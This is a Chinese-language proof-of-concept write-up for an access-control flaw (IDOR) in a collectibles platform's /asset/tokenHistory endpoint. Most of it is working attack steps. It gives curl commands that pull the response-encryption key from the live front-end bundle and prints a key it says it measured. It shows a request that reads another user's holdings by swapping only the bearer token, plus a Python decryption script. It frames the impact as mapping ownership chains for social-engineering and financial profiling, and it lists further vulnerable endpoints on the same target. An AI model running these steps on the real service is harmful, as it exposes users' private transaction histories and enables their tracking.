# GET /asset/tokenHistory 藏品流转记录 IDOR（跨用户读取）

## 前置条件
- 两个普通用户账号 A（受害者）、B（验证者），admin=false 即可，各持有效 `Authorization: Bearer <accessToken>`。
- 受害者 A 持有一件藏品，已知其：
  - `assetId`：数字（本例 5622385）
  - `tokenId`：32 位 hex（本例 ee88391bd21245b5990320e2399790b3）
  来源：受害者本人藏品页、`/asset/*` 列表接口、他人交易/铸造单回显。
- 响应体为 AES-128-ECB 加密。密钥为 32 位 hex，**必须从当前线上前端 bundle 现取**
  （本目标实测 `6DF3AE10ADB6B41405DE92C1300CEA6A`，发版会变，不要写死）。

## 0. 从 bundle 取 AES key
```bash
T=https://<TARGET>
curl -sS --noproxy '*' "$T/" -o index.html
grep -oE '/[A-Za-z0-9_./-]+\.js' index.html | sort -u   # 拿到主 bundle 与懒加载 chunk
# 逐个下载后在 chunk 里找 32 位 hex 常量与加密调用
grep -nE 'AES|encrypt\(|mode|ECB|[0-9A-Fa-f]{32}' chunk.js
```

## 1. 阳性对照：A 用自己 token 读自己的藏品
```bash
curl -sS --noproxy '*' \
  "$T/asset/tokenHistory?tokenId=<A_tokenId>&assetId=<A_assetId>" \
  -H "Authorization: Bearer <A_TOKEN>" -o r_A_tokhist.txt
# 期望 HTTP 200，body 为一段 AES-128-ECB 密文
```

## 2. 越权：B 用自己 token 读 A 的藏品（URL 完全相同，只换 token）
```bash
curl -sS --noproxy '*' \
  "$T/asset/tokenHistory?tokenId=<A_tokenId>&assetId=<A_assetId>" \
  -H "Authorization: Bearer <B_TOKEN>" -o r_B_tokhist.txt
# 期望 HTTP 200，密文与步骤 1 完全一致 → 无归属校验
```

## 3. 负控：同一个 B token 打同资产的详情接口
```bash
curl -sS --noproxy '*' -i "$T/asset/get/<A_assetId>" \
  -H "Authorization: Bearer <B_TOKEN>"
# 期望 HTTP 500 {"code":1009,"error":"No records found."}
# 作用：证明服务端对 /asset/get 有 ownerId 过滤，tokenHistory 的 200 不是"数据本来就公开"
```

## 4. 解密回显
```python
import base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

KEY = bytes.fromhex("<32位hex key>")   # 从当次 bundle 现取

def dec(payload: str) -> str:
    s = payload.strip().strip('"')
    try:
        raw = bytes.fromhex(s)                      # 若为 hex 形态
    except ValueError:
        raw = base64.b64decode(s + "=" * (-len(s) % 4))  # 若为 base64 形态
    pt = AES.new(KEY, AES.MODE_ECB).decrypt(raw)
    return unpad(pt, 16).decode("utf-8", "replace")

print(dec(open("r_B_tokhist.txt").read()))
```

解密后字段形态（实测）：
```json
[{"id":"56214085","tokenId":"ee88391bd21245b5990320e2399790b3",
  "operation":"...","orderId":"56213886",
  "fromUser":"...","fromUserId":"155",
  "toUser":"0x...","toUserId":"38612815",
  "createdAt":"2026-11-10 22:39:11"}]
```

## 判据
1. 步骤 2 返回 HTTP 200（而非 401/403/1009）；
2. 解密结果与步骤 1（A 自己调用）逐字节一致；
3. 该记录的主键 `id`/`tokenId` 对应的持有者不是 B，即 `toUserId`（或 `fromUserId`）不含 B 的 uid；
4. 步骤 3 负控返回 1009，排除"该接口本就公开"。

满足 1+2+3+4 才是实锤。

## 影响
可枚举任意藏品的完整持有链（谁在什么时候以什么价格从谁手里拿到、对应哪张订单），
支撑后续交易关系图谱、社工定位与资金面研判。

## 失败时的常见原因
- **只测了 `/asset/get` 就下结论**：两个接口是两套校验，必须各自单独验证。
- `tokenId` 填错（长度对但不是该资产的 token）→ 200 空数组或 1009，别当阴性；先用 A 自己 token 回读一次确认参数正确。
- AES key 取错（发版换 key）→ 解密乱码或 `unpad` 抛异常，**不等于漏洞不存在**，先修 key 再判。
- 本机有 HTTP 代理 → 拿到代理页 / TLS 重置造成假阴性，务必 `--noproxy '*'`。
- 序列化差异：同一记录不同时间调用某些字段可能为空（如 orderId 未落库时），比对请以 `tokenId + id` 主键为准，不要整段字符串比对。

## 同类面提示
该后端大量 `/xxx/all`、`/xxx/get/{id}`、`/xxxHistory` 接口只挂全局登录过滤器、不校验资源归属
（同目标已知 /userAddress/all、/mintOrder/get/{id}、/userDetail/get/{id} 同病）。
对每个"登录后可读、按 id 取资源"的接口，都按本条目 1→2→3 三步跑一遍。